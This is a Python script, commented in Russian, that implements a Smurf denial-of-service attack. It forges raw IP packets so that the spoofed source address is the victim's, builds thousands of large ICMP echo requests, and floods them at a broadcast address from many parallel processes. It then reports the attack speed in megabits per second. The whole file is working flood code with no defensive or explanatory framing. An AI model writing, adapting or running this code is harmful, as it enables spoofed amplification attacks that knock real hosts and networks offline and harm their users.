import socket
import struct
import time
import ipaddress
import os
from multiprocessing import Process, Value, Event

from utils import calculate_checksum
from values import ICMP_ECHO_REQUEST

# Настройки
PAYLOAD_SIZE = 1500           # размер полезной нагрузки (байт)
PACKET_COUNT = 10000          # всего пакетов
CPU_CORES = os.cpu_count()    # количество ядер
PROCESSES = min(50, CPU_CORES * 2)  # количество процессов
BATCH_SIZE = 4                # количество пакетов в одном "батче" для sendto

def build_icmp_echo(seq, payload_size=PAYLOAD_SIZE):
    icmp_type = ICMP_ECHO_REQUEST
    code = 0
    checksum_icmp = 0
    identifier = 1234
    sequence = seq
    payload = b'Q' * payload_size

    icmp_header = struct.pack('!BBHHH', icmp_type, code, checksum_icmp, identifier, sequence)
    checksum_icmp = calculate_checksum(icmp_header + payload)
    icmp_header = struct.pack('!BBHHH', icmp_type, code, checksum_icmp, identifier, sequence)
    return icmp_header + payload

def build_ip_header(source_ip, dest_ip, payload_len):
    version = 4
    ihl = 5
    ver_ihl = (version << 4) + ihl
    tos = 0
    total_length = 20 + payload_len
    identification = 54321
    flags_offset = 0
    ttl = 64
    protocol = socket.IPPROTO_ICMP
    checksum_ip = 0

    src = socket.inet_aton(source_ip)
    dst = socket.inet_aton(dest_ip)

    ip_header = struct.pack('!BBHHHBBH4s4s',
        ver_ihl, tos, total_length, identification, flags_offset,
        ttl, protocol, checksum_ip, src, dst)

    checksum_ip = calculate_checksum(ip_header)
    ip_header = struct.pack('!BBHHHBBH4s4s',
        ver_ihl, tos, total_length, identification, flags_offset,
        ttl, protocol, checksum_ip, src, dst)
    return ip_header

def worker(target_ip, broadcast_ip, start_idx, end_idx, packet_block, total_bytes, start_event):
    try:
        # RAW socket; мы указываем IP_HDRINCL, чтобы использовать наш IP-заголовок
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        # требуются права root/admin
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)   # <-- важно для spoofing
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)  # разрешаем отправку broadcast
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 50 * 1024 * 1024)  # 50 MB буфер
    except PermissionError:
        print("[ERROR] Нужно запускать с правами администратора/root")
        return

    start_event.wait()  # ждём сигнал старта

    local_total = 0
    # Отправка пакетами блоками для ускорения
    for i in range(start_idx, end_idx, BATCH_SIZE):
        batch = packet_block[i:min(i+BATCH_SIZE, end_idx)]
        for pkt in batch:
            s.sendto(pkt, (broadcast_ip, 0))
        local_total += sum(len(pkt) for pkt in batch)

    with total_bytes.get_lock():
        total_bytes.value += local_total

def smurf_attack(target_ip, broadcast_ip, packet_count=PACKET_COUNT):
    print(f"[INFO] CPU cores: {CPU_CORES}, processes: {PROCESSES}, payload: {PAYLOAD_SIZE} bytes")

    # Предсоздание всех пакетов
    packet_block = []
    for i in range(packet_count):
        icmp_pkt = build_icmp_echo(i)
        ip_hdr = build_ip_header(target_ip, broadcast_ip, len(icmp_pkt))
        packet_block.append(ip_hdr + icmp_pkt)

    total_bytes = Value('i', 0)
    start_event = Event()
    procs = []

    packets_per_proc = packet_count // PROCESSES
    extra = packet_count % PROCESSES

    start_idx = 0
    for i in range(PROCESSES):
        end_idx = start_idx + packets_per_proc + (1 if i < extra else 0)
        p = Process(target=worker, args=(target_ip, broadcast_ip, start_idx, end_idx,
                                         packet_block, total_bytes, start_event))
        p.start()
        procs.append(p)
        start_idx = end_idx

    # Замер времени и старт процессов
    start_time = time.time()
    start_event.set()

    for p in procs:
        p.join()

    duration = time.time() - start_time
    speed_mbps = (total_bytes.value * 8 / duration) / 1e6
    print(f"[RESULT] Отправлено {total_bytes.value} байт за {duration:.3f} сек")
    print(f"[RESULT] Скорость атаки: {speed_mbps:.2f} Мбит/с")